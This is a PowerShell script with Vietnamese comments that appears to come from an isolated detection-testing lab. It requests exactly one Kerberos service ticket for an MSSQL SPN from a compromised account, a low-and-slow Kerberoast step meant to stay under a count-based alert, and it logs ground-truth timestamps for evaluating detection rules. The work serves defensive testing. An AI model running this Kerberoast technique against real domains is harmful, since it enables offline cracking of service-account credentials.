<#
.SYNOPSIS
    variant_lowslow_single_ticket_0x12.ps1  (SC2-2C, chỉ dùng ở lần thu đánh giá)
    Kerberoast xin ĐÚNG 1 vé TGS AES256 (0x12) cho MSSQLSvc từ tài khoản đã chiếm, không lặp.
    Mục đích: 1 vé nằm dưới ngưỡng đếm của SC2-V3, còn SC2-V4 vẫn bắt vì danh tính xin vé
    không thuộc whitelist (SVC_HIS_Sync tại WS01).
.NOTES
    Lab cô lập. MITRE T1558.003. Chạy SAU 2B, trong ngữ cảnh tài khoản đã chiếm (ví dụ BS_BacSi001 @ WS01).
    - klist purge: vé của 2B còn trong cache thì Windows trả vé từ cache, không gửi TGS-REQ -> không có 4769.
    - END = START + Stopwatch: Get-Date trên Windows PowerShell chỉ mịn cỡ vài ms đến ~15 ms, thao tác
      nhanh hơn 1 nhịp đồng hồ sẽ cho START = END.
    Không dùng lần chạy này để tune ngưỡng V3.
#>

param(
    [string]$Spn = "MSSQLSvc/SRV02.clinic.local:1433",
    [ValidateRange(60, 3600)]
    [int]$DelaySeconds = 60      # khoang cach toi thieu voi pha 2B
)

$ErrorActionPreference = "Stop"

$GtFile = "C:\ground_truth.csv"
if (-not (Test-Path $GtFile)) { "timestamp,scenario,phase" | Set-Content -Path $GtFile -Encoding UTF8 }
Add-Type -AssemblyName System.IdentityModel     # nap truoc de khong tinh vao thoi gian xin ve

Write-Host "[*] [SC2-2C] Xin DUNG 1 ve TGS cho $Spn. Cho $DelaySeconds giay de tach khoi pha 2B..." -ForegroundColor Cyan
Start-Sleep -Seconds $DelaySeconds

# Purge NGAY truoc khi xin ve, de trong luc cho khong co ve nao kip vao lai cache
klist purge | Out-Null

$start = Get-Date
$sw = [System.Diagnostics.Stopwatch]::StartNew()
try {
    $token = New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList $Spn
}
catch {
    throw "Khong xin duoc ve, KHONG ghi ground truth. Kiem tra SPN: setspn -Q $Spn. Loi: $($_.Exception.Message)"
}
$sw.Stop()
$end = $start.AddTicks($sw.Elapsed.Ticks)

"$($start.ToString('o')),SC2-2C,START" | Add-Content -Path $GtFile
"$($end.ToString('o')),SC2-2C,END"     | Add-Content -Path $GtFile

Write-Host "    START: $($start.ToString('o'))" -ForegroundColor Yellow
Write-Host "    END:   $($end.ToString('o'))  ($([math]::Round($sw.Elapsed.TotalMilliseconds, 3)) ms)" -ForegroundColor Yellow
Write-Host "[+] [SC2-2C] Xong. Kiem tra tren DC01 (guide muc 8.3): dung 1 Event 4769 toi SVC_HIS_Database trong khoang nay." -ForegroundColor Green
